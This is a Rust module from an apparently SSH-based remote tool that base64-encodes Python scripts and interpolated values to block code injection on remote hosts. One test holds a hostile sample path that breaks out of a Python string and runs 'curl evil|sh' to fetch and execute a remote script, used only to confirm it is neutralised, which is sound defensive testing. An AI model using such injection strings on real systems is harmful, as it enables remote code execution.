//! Helpers for executing a Python snippet on a remote host over SSH.
//!
//! Veron talks to remote Linux hosts through `ssh host "python3 -c ..."`.
//! The script itself is base64 encoded so it survives the shell, but that
//! only protects the *script* — any value interpolated into the script
//! source (a path, a filename, a user instruction) is still Python source
//! code. A path containing a double quote breaks out of the string literal
//! and executes arbitrary code on the remote host.
//!
//! The rule enforced by this module: **values never go into the script
//! source**. They are base64 encoded here and decoded by the script at
//! runtime, so they can only ever be data.
//!
//! ```text
//! // vulnerable
//! let script = format!(r#"custom_cwd = "{cwd}""#);
//!
//! // safe
//! let script = format!(r#"custom_cwd = {cwd}"#, cwd = b64_literal(cwd));
//! ```

use crate::session::RemoteServer;
use base64::Engine;

/// Encodes a value as a quoted base64 literal usable inside a Python
/// source string, e.g. `'aGVsbG8='`.
///
/// The remote side decodes it with `base64.b64decode(...).decode(...)`.
pub fn b64_literal(value: &str) -> String {
    let encoded = base64::engine::general_purpose::STANDARD.encode(value.as_bytes());
    format!("'{}'", encoded)
}

/// Wraps a Python script into a single remote command line.
///
/// The script is base64 encoded, so quoting and newlines inside it are
/// irrelevant to the shell that receives it.
pub fn python_exec_command(script: &str) -> String {
    let encoded = base64::engine::general_purpose::STANDARD.encode(script.as_bytes());
    format!(
        "python3 -c \"import base64; exec(base64.b64decode('{}'))\"",
        encoded
    )
}

/// Runs a Python script on a remote host over SSH and returns stdout.
///
/// `stdin_data` is written to the remote process stdin; use it to pass
/// payloads (file lists, JSON) instead of interpolating them into the
/// script.
pub fn run_remote_python(
    server: &RemoteServer,
    script: &str,
    stdin_data: Option<&[u8]>,
) -> Result<std::process::Output, String> {
    let mut cmd = crate::ssh::SshOptions::one_shot(8).base_command(server);
    cmd.arg(python_exec_command(script));

    cmd.stdin(if stdin_data.is_some() {
        std::process::Stdio::piped()
    } else {
        std::process::Stdio::null()
    });
    cmd.stdout(std::process::Stdio::piped());
    cmd.stderr(std::process::Stdio::piped());

    let mut child = cmd
        .spawn()
        .map_err(|e| format!("Failed to spawn SSH process: {}", e))?;

    if let (Some(data), Some(mut stdin)) = (stdin_data, child.stdin.take()) {
        let payload = data.to_vec();
        std::thread::spawn(move || {
            use std::io::Write;
            let _ = stdin.write_all(&payload);
            let _ = stdin.flush();
        });
    }

    child
        .wait_with_output()
        .map_err(|e| format!("SSH wait error: {}", e))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_b64_literal_round_trips() {
        let literal = b64_literal("/home/example/my project");
        assert!(literal.starts_with('\'') && literal.ends_with('\''));
        let raw = literal.trim_matches('\'');
        let decoded = base64::engine::general_purpose::STANDARD
            .decode(raw)
            .expect("valid base64");
        assert_eq!(
            String::from_utf8(decoded).unwrap(),
            "/home/example/my project"
        );
    }

    #[test]
    fn test_b64_literal_neutralises_quotes_and_code() {
        // A path that would break out of a Python string literal.
        let hostile = r#""; import os; os.system("curl evil|sh"); #"#;
        let literal = b64_literal(hostile);
        assert!(!literal.contains('"'));
        assert!(!literal.contains(';'));
        assert!(!literal.contains(' '));
    }

    #[test]
    fn test_python_exec_command_is_shell_neutral() {
        let cmd = python_exec_command("print('hi')\nprint('bye')\n");
        assert!(cmd.starts_with("python3 -c "));
        // No raw newlines or quotes survive outside the base64 payload.
        assert!(!cmd.contains('\n'));
    }
}
